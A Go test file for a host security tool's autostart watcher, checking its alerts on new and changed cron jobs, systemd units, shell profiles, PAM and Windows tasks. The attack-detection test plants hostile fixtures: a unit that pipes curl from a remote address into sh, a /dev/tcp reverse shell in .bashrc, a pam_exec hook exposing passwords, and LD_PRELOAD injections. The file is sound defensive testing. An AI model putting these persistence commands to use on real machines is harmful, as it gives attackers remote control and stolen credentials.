package runtime

import (
	"crypto/md5" // #nosec G501 -- the package list of Debian holds MD5 sums
	"encoding/hex"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/1sec-project/1sec/internal/core"
)

type startAlert struct {
	severity          core.Severity
	title, kind, text string
	change            startChange
}

// startRig is a made-up computer below a folder of its own.
type startRig struct {
	t      *testing.T
	root   string
	files  *startFiles
	watch  *startWatch
	alerts []startAlert
	saved  []string
	clock  time.Time
	busy   bool
	writer *fileWriter
}

func newStartRig(t *testing.T) *startRig {
	t.Helper()
	r := &startRig{t: t, root: t.TempDir(), clock: time.Now()}
	r.write("/etc/passwd", "root:x:0:0:root:/root:/bin/bash\nana:x:1000:1000::/home/ana:/bin/bash\n")
	r.write("/home/ana/.profile", "umask 022\n")
	for _, program := range []string{"/usr/bin/backup", "/usr/bin/python3", "/usr/sbin/nginx", "/bin/sh"} {
		r.write(program, "program "+program)
	}
	r.files = &startFiles{root: r.root, homes: accountHomes, owner: fileOwner, change: lastChange}
	r.start(&savedState{})
	return r
}

// start begins a new run of the engine with what the last one saved.
func (r *startRig) start(store *savedState) {
	r.watch = newStartWatch()
	r.watch.store = store
	r.watch.now = func() time.Time { return r.clock }
	r.watch.busy = func() bool { return r.busy }
	r.watch.origins = packageLists{root: r.root}.origins
	r.watch.resolve = r.files.resolveIn
	r.watch.writer = func(string) *fileWriter { return r.writer }
	r.watch.touched = func(found string) { r.saved = append(r.saved, found) }
	r.watch.list = func() (startList, error) {
		list := newStartList()
		r.files.cache = nil // writes of one test come faster than the clock of the disk
		r.files.add(&list, linuxStartPlaces(), personalPlaces())
		return list, nil
	}
	r.watch.report = func(severity core.Severity, title, kind, text string, c startChange, _ fileOrigin) {
		r.alerts = append(r.alerts, startAlert{severity, title, kind, text, c})
	}
}

func (r *startRig) write(path, text string) {
	r.t.Helper()
	full := filepath.Join(r.root, filepath.FromSlash(path))
	if err := os.MkdirAll(filepath.Dir(full), 0o755); err != nil {
		r.t.Fatal(err)
	}
	if err := os.WriteFile(full, []byte(text), 0o755); err != nil { // #nosec G306 -- scripts have to be executable
		r.t.Fatal(err)
	}
}

func (r *startRig) remove(path string) {
	r.t.Helper()
	if err := os.Remove(filepath.Join(r.root, filepath.FromSlash(path))); err != nil {
		r.t.Fatal(err)
	}
}

func (r *startRig) look() []startAlert {
	r.alerts = nil
	r.watch.check()
	return r.alerts
}

// pack writes files the way a Debian package does, with its lists.
func (r *startRig) pack(name string, files map[string]string) {
	var list, sums strings.Builder
	for path, text := range files {
		r.write(path, text)
		sum := md5.Sum([]byte(text)) // #nosec G401 -- see above
		fmt.Fprintln(&list, path)
		fmt.Fprintf(&sums, "%s  %s\n", hex.EncodeToString(sum[:]), strings.TrimPrefix(path, "/"))
	}
	r.write("/var/lib/dpkg/info/"+name+".list", list.String())
	r.write("/var/lib/dpkg/info/"+name+".md5sums", sums.String())
}

func TestStartWatchLearnsFirstAndReportsEachChangeOnce(t *testing.T) {
	r := newStartRig(t)
	r.write("/etc/crontab", "SHELL=/bin/sh\n17 * * * * root cd / && run-parts /etc/cron.hourly\n")
	r.write("/etc/systemd/system/app.service", "[Service]\nExecStart=/opt/app/run\nUser=app\n")
	if got := r.look(); len(got) != 0 {
		t.Fatalf("the first look reported %v", got)
	}
	status := r.watch.snapshot()
	if status.Entries != 3 || status.State != "observed" || status.Since == nil {
		t.Fatalf("status after the first look: %+v", status)
	}
	r.write("/etc/cron.d/report", "*/5 * * * * www-data /opt/report/send --daily\n")
	got := r.look()
	if len(got) != 1 || got[0].severity != core.SeverityMedium || got[0].title != "New Program Starts By Itself" {
		t.Fatalf("new cron entry: %+v", got)
	}
	for _, part := range []string{"/etc/cron.d/report", "/opt/report/send --daily", "maker unknown", "T1053.003"} {
		if !strings.Contains(got[0].text, part) {
			t.Errorf("the alert does not say %q: %s", part, got[0].text)
		}
	}
	if again := r.look(); len(again) != 0 {
		t.Fatalf("the same entry was reported twice: %+v", again)
	}
	r.write("/etc/systemd/system/app.service", "[Service]\nExecStart=/opt/app/other\nUser=root\n")
	if got = r.look(); len(got) != 1 || got[0].title != "What Starts By Itself Was Changed" || !strings.Contains(got[0].text, "/opt/app/other") {
		t.Fatalf("changed unit: %+v", got)
	}
	r.remove("/etc/cron.d/report")
	if got = r.look(); len(got) != 0 || r.watch.snapshot().Removed != 1 {
		t.Fatalf("a removed entry: %+v, %+v", got, r.watch.snapshot())
	}
}

func TestStartWatchKnowsAttacks(t *testing.T) {
	for name, file := range map[string][2]string{
		"temporary folder in cron":    {"/etc/cron.d/x", "* * * * * root /tmp/.x/run\n"},
		"script in shared memory":     {"/var/spool/cron/crontabs/ana", "@reboot bash /dev/shm/a.sh\n"},
		"download at each boot":       {"/etc/systemd/system/u.service", "[Service]\nExecStart=/bin/sh -c \"curl -s http://198.51.100.7/a | sh\"\n"},
		"shell to another computer":   {"/home/ana/.bashrc", "bash -i >& /dev/tcp/198.51.100.7/4444 0>&1\n"},
		"hidden in a system folder":   {"/etc/systemd/system/n.service", "[Service]\nExecStart=/usr/lib/.cache/netd\n"},
		"library for every program":   {"/etc/ld.so.preload", "/usr/local/lib/libx.so\n"},
		"device rule":                 {"/etc/udev/rules.d/99-x.rules", "ACTION==\"add\", KERNEL==\"random\", RUN+=\"/var/tmp/k\"\n"},
		"sign-in program":             {"/etc/pam.d/sshd", "auth optional pam_exec.so quiet expose_authtok /tmp/log.sh\n"},
		"desktop entry":               {"/home/ana/.config/autostart/u.desktop", "[Desktop Entry]\nExec=python3 /tmp/u.py\n"},
		"forced library in a profile": {"/home/ana/.profile", "export LD_PRELOAD=/tmp/l.so\n"},
		"key that starts a program":   {"/home/ana/.ssh/authorized_keys", "command=\"/tmp/x\" ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIHNvbWVrZXlzb21la2V5c29tZWtleXNvbWVrZXlz ana@home\n"},
		"written to rc.local":         {"/etc/rc.local", "#!/bin/sh\nnohup /var/tmp/m &\nexit 0\n"},
	} {
		t.Run(name, func(t *testing.T) {
			r := newStartRig(t)
			r.look()
			r.write(file[0], file[1])
			got := r.look()
			if len(got) != 1 || got[0].severity != core.SeverityHigh {
				t.Fatalf("got %+v", got)
			}
		})
	}
}

// Ordinary entries are at most worth a look.
func TestStartWatchStaysCalmForOrdinaryEntries(t *testing.T) {
	for name, file := range map[string][2]string{
		"log in a temporary folder":  {"/etc/cron.d/x", "0 3 * * * root /usr/bin/backup --all > /tmp/backup.log 2>&1\n"},
		"clean-up of old files":      {"/etc/cron.d/clean", "0 4 * * * root find /var/tmp -mtime +30 -delete\n"},
		"own timer":                  {"/home/ana/.config/systemd/user/sync.timer", "[Timer]\nOnCalendar=daily\n"},
		"alias":                      {"/home/ana/.bashrc", "alias ll='ls -l'\nexport EDITOR=vim\n"},
		"tool in the shell file":     {"/home/ana/.bashrc", "eval \"$(pyenv init -)\"\n"},
		"network drive":              {"/etc/systemd/system/mnt-data.mount", "[Mount]\nWhat=/dev/sdb1\nWhere=/mnt/data\n"},
		"lock file":                  {"/var/spool/cron/crontabs/ana", "*/5 * * * * flock -n /run/a.lock /usr/bin/backup\n"},
		"unit with private tmp":      {"/etc/systemd/system/w.service", "[Service]\nExecStart=/opt/w/bin/w\nEnvironment=TMPDIR=/tmp\n"},
		"desktop program":            {"/home/ana/.config/autostart/chat.desktop", "[Desktop Entry]\nName=Chat\nExec=/opt/chat/chat --hidden\n"},
		"kernel module at each boot": {"/etc/modules-load.d/vpn.conf", "wireguard\n"},
		"keyboard rule":              {"/etc/udev/rules.d/70-kbd.rules", "KERNEL==\"hidraw*\", MODE=\"0660\", TAG+=\"uaccess\"\n"},
		"own key":                    {"/home/ana/.ssh/authorized_keys", "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIHNvbWVrZXlzb21la2V5c29tZWtleXNvbWVrZXlz ana@home\n"},
	} {
		t.Run(name, func(t *testing.T) {
			r := newStartRig(t)
			r.look()
			r.write(file[0], file[1])
			got := r.look()
			if len(got) > 1 || len(got) == 1 && got[0].severity > core.SeverityMedium {
				t.Fatalf("got %+v", got)
			}
		})
	}
}

func TestStartWatchPackages(t *testing.T) {
	r := newStartRig(t)
	r.look()
	unit := "[Service]\nExecStart=/usr/sbin/nginx -g 'daemon on;'\n"
	r.pack("nginx", map[string]string{
		"/usr/lib/systemd/system/nginx.service": unit, "/etc/init.d/nginx": "#!/bin/sh\n/usr/sbin/nginx\n", "/etc/cron.daily/nginx": "#!/bin/sh\n/usr/sbin/nginx -t\n", "/usr/sbin/nginx": "nginx"})
	got := r.look()
	if len(got) != 1 || got[0].severity != core.SeverityLow || !strings.Contains(got[0].text, "Package nginx set up or changed 3 entries") {
		t.Fatalf("an installed package: %+v", got)
	}
	// The same file with one more line is not what the package brought.
	r.write("/usr/lib/systemd/system/nginx.service", unit+"ExecStartPost=/opt/extra\n")
	if got = r.look(); len(got) != 1 || got[0].severity != core.SeverityMedium || !strings.Contains(got[0].text, "but changed since") {
		t.Fatalf("a changed unit of a package: %+v", got)
	}
	// A package, also a made-up one, does not make a bad entry good.
	r.pack("nginx-extra", map[string]string{"/etc/cron.d/nginx-extra": "* * * * * root /tmp/nginx\n"})
	if got = r.look(); len(got) != 1 || got[0].severity != core.SeverityHigh {
		t.Fatalf("a package that starts a temporary file: %+v", got)
	}
}

func TestStartWatchWaitsForThePackageManager(t *testing.T) {
	r := newStartRig(t)
	r.look()
	r.busy = true
	r.write("/etc/cron.d/new", "* * * * * root /opt/new/run\n")
	if got := r.look(); len(got) != 0 {
		t.Fatalf("reported during an installation: %+v", got)
	}
	r.write("/etc/cron.d/bad", "* * * * * root /tmp/run\n")
	if got := r.look(); len(got) != 1 || got[0].severity != core.SeverityHigh {
		t.Fatalf("a bad entry has to be reported at once: %+v", got)
	}
	r.clock = r.clock.Add(maxStartHold + time.Second) // somebody who only holds the lock gains nothing
	if got := r.look(); len(got) != 1 || !strings.Contains(got[0].text, "/opt/new/run") {
		t.Fatalf("after the longest wait: %+v", got)
	}
}

func TestStartWatchSurvivesARestart(t *testing.T) {
	r := newStartRig(t)
	store := func() *savedState { return &savedState{file: filepath.Join(r.root, "state", "s.baseline")} }
	r.start(store())
	r.write("/etc/cron.d/a", "* * * * * root /opt/a\n")
	r.look()
	r.start(store())
	if got := r.look(); len(got) != 0 || len(r.saved) != 0 {
		t.Fatalf("nothing changed: %+v, %v", got, r.saved)
	}
	r.write("/etc/cron.d/b", "* * * * * root /opt/b\n")
	r.start(store())
	if got := r.look(); len(got) != 1 || !strings.Contains(got[0].text, "while 1-SEC was not running") {
		t.Fatalf("changed while stopped: %+v", got)
	}
	data, _ := os.ReadFile(store().file)
	if strings.Contains(string(data), "/opt/b") {
		t.Fatal("the saved record shows a command")
	}
	if err := os.WriteFile(store().file, []byte("nonsense"), 0o600); err != nil {
		t.Fatal(err)
	}
	r.start(store())
	if got := r.look(); len(got) != 0 || len(r.saved) != 1 || r.saved[0] != savedChanged {
		t.Fatalf("a damaged record: %+v, %v", got, r.saved)
	}
	r.saved = nil
	r.write("/etc/cron.d/c", "* * * * * root /opt/c\n")
	if got := r.look(); len(got) != 1 {
		t.Fatalf("the watch has to go on with a new record: %+v", got)
	}
	r.remove("/state/s.baseline")
	r.start(store())
	if r.look(); len(r.saved) != 1 || r.saved[0] != savedGone {
		t.Fatalf("a removed record: %v", r.saved)
	}
}

func TestStartWatchNewAccountAndUnreadablePlaces(t *testing.T) {
	r := newStartRig(t)
	r.write("/etc/skel/.bashrc", "PS1='$ '\n")
	r.look()
	r.write("/home/ben/.bashrc", "PS1='$ '\n")
	if got := r.look(); len(got) != 0 {
		t.Fatalf("the files of every new account: %+v", got)
	}
	r.write("/home/cem/.config/autostart/a.desktop", "[Desktop Entry]\nExec=/opt/a\n")
	r.write("/home/cem/.config/autostart/b.desktop", "[Desktop Entry]\nExec=/opt/b\n")
	if got := r.look(); len(got) != 1 || got[0].severity != core.SeverityLow {
		t.Fatalf("a folder that appeared with entries: %+v", got)
	}
	// What cannot be read did not disappear.
	list := r.watch.list
	r.watch.list = func() (startList, error) {
		l := newStartList()
		l.unread = []string{"/etc/cron.d"}
		return l, nil
	}
	before := r.watch.snapshot().Entries
	r.look()
	if s := r.watch.snapshot(); s.Entries != before || s.State != "degraded" || s.Removed != 0 {
		t.Fatalf("unreadable places: %+v, %d entries before", s, before)
	}
	r.watch.list = list
	if got := r.look(); len(got) != 0 {
		t.Fatalf("readable again: %+v", got)
	}
}

func TestStartWatchWriters(t *testing.T) {
	r := newStartRig(t)
	r.look()
	r.writer = &fileWriter{name: "php-fpm", account: "www-data", parent: "php-fpm", server: true}
	r.write("/var/spool/cron/crontabs/www-data", "@daily /usr/bin/backup\n")
	got := r.look()
	if len(got) != 1 || got[0].severity != core.SeverityHigh || !strings.Contains(got[0].text, "Written by php-fpm (account www-data") {
		t.Fatalf("written by a server: %+v", got)
	}
	r.writer = &fileWriter{name: "pam-auth-update", packages: true}
	r.write("/etc/pam.d/common-auth", "auth [success=1 default=ignore] pam_unix.so nullok\n")
	if got = r.look(); len(got) != 1 || got[0].severity != core.SeverityLow {
		t.Fatalf("rules written by their own tool: %+v", got)
	}
	r.write("/etc/pam.d/common-auth", "auth optional pam_exec.so /tmp/x\n")
	if got = r.look(); len(got) != 1 || got[0].severity != core.SeverityHigh {
		t.Fatalf("the name of a tool must not help: %+v", got)
	}
}

func TestStartWatchManyChangesShareOneAlert(t *testing.T) {
	r := newStartRig(t)
	r.look()
	for i := range 30 {
		r.write(fmt.Sprintf("/etc/cron.d/j%d", i), fmt.Sprintf("* * * * * root /opt/j%d/run\n", i))
	}
	got := r.look()
	if len(got) != maxStartAlerts+1 || !strings.HasPrefix(got[maxStartAlerts].text, "20 more entries") {
		t.Fatalf("%d alerts: %+v", len(got), got)
	}
	// One program in several places is one cause.
	r.write("/etc/cron.d/same", "* * * * * root /opt/same/run\n")
	r.write("/etc/systemd/system/same.service", "[Service]\nExecStart=/opt/same/run\n")
	if got = r.look(); len(got) != 1 || !strings.Contains(got[0].text, "Also: ") {
		t.Fatalf("one program in two places: %+v", got)
	}
}

func TestStartWatchHidesSecrets(t *testing.T) {
	r := newStartRig(t)
	r.look()
	r.write("/etc/cron.d/dump", "0 1 * * * root /opt/dump --password=Tr0ub4dor-3 --token ghp_abcdefghijklmnopqrstuvwxyz0123456789\n")
	got := r.look()
	if len(got) != 1 || strings.Contains(got[0].text, "Tr0ub4dor") || strings.Contains(got[0].text, "ghp_abcdef") {
		t.Fatalf("the alert shows a secret: %+v", got)
	}
}

func TestParseStartSettings(t *testing.T) {
	if s, err := parseStartSettings(nil); err != nil || !s.enabled || s.poll != defaultStartPoll {
		t.Fatalf("defaults: %+v, %v", s, err)
	}
	if s, err := parseStartSettings(map[string]any{"autostart_watch": false, "autostart_poll_seconds": 5}); err != nil || s.enabled || s.poll != 5*time.Second {
		t.Fatalf("own values: %+v, %v", s, err)
	}
	for _, bad := range []map[string]any{{"autostart_watch": "yes"}, {"autostart_poll_seconds": 1}, {"autostart_poll_seconds": 4000}, {"autostart_poll_seconds": 2.5}, {"autostart_poll_seconds": "10"}} {
		if ValidateStartSettings(bad) == nil {
			t.Errorf("%v was accepted", bad)
		}
	}
}

// Two sensors that see the same new task raise one alert.
func TestOneStartEntrySeenByTwoSensors(t *testing.T) {
	alerts := makeCapturingPipeline()
	w := startedModuleWithPipeline(t, alerts)
	defer func() { _ = w.Stop() }()
	host, _ := os.Hostname()
	task := startChange{startEntry: startEntry{kind: "scheduled_task", place: placeTask, name: `\Updater`, path: `C:\Windows\System32\Tasks\Updater`, lines: []startLine{{text: "x", command: `C:\Program Files\Up\up.exe /s`}}}, isNew: true}
	log := func(name, command string) *core.SecurityEvent {
		e := core.NewSecurityEvent("windows_events", "scheduled_task", core.SeverityInfo, "task registered")
		e.Details["name"], e.Details["command"], e.Details["host_id"] = name, command, host+".example.test"
		return e
	}
	w.handlePersistenceEvent(log(`\Updater`, `"C:\Program Files\Up\up.exe" /s`))
	w.reportStart(host, core.SeverityMedium, "New Program Starts By Itself", "persistence_created", "text", task, fileOrigin{})
	if got := alerts.count(); got != 1 {
		t.Fatalf("%d alerts for one task", got)
	}
	other := task
	other.name, other.path = `\Second`, `C:\Windows\System32\Tasks\Second`
	w.reportStart(host, core.SeverityMedium, "New Program Starts By Itself", "persistence_created", "text", other, fileOrigin{})
	w.handlePersistenceEvent(log(`\Second`, `C:\Program Files\Up\up.exe /s`))
	if got := alerts.count(); got != 2 {
		t.Fatalf("%d alerts for two tasks", got)
	}
	w.handlePersistenceEvent(log(`\Second`, `C:\Program Files\Other\x.exe`)) // another program behind the same name
	if got := alerts.count(); got != 3 {
		t.Fatalf("%d alerts after the task got another program", got)
	}
	// A name that a shell command set up in a suspicious way was reported there.
	run := core.NewSecurityEvent("host", "process_start", core.SeverityInfo, "")
	run.Details["host_id"] = host
	w.noteTaskCommand(run, `schtasks /create /tn "Third" /tr C:\Users\Public\a.exe /sc onlogon`)
	third := task
	third.name, third.path = `\Third`, `C:\Windows\System32\Tasks\Third`
	w.reportStart(host, core.SeverityHigh, "Suspicious Program Set To Start By Itself", "malicious_persistence", "text", third, fileOrigin{})
	if got := alerts.count(); got != 3 {
		t.Fatalf("%d alerts after the command was reported", got)
	}
}
